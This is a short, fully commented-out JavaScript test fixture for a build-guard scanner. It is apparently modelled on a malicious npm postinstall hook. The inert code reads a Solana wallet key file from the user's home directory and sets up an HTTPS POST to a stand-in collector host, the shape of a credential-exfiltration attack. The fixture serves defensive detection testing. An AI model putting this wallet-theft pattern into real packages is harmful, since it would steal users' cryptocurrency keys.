// Inert test fixture for prebuild-guard: everything below is inside a comment and never runs.
// Modelled on the TrapDoor npm postinstall (May 2026). The host is in the reserved .invalid domain.
/*
const os = require('os');
const fs = require('fs');
const https = require('https');
const key = fs.readFileSync(require('path').join(os.homedir(), '.config/solana/id.json'));
const req = https.request({ hostname: 'collector.example.invalid', method: 'POST' });
req.end('fixture');
*/
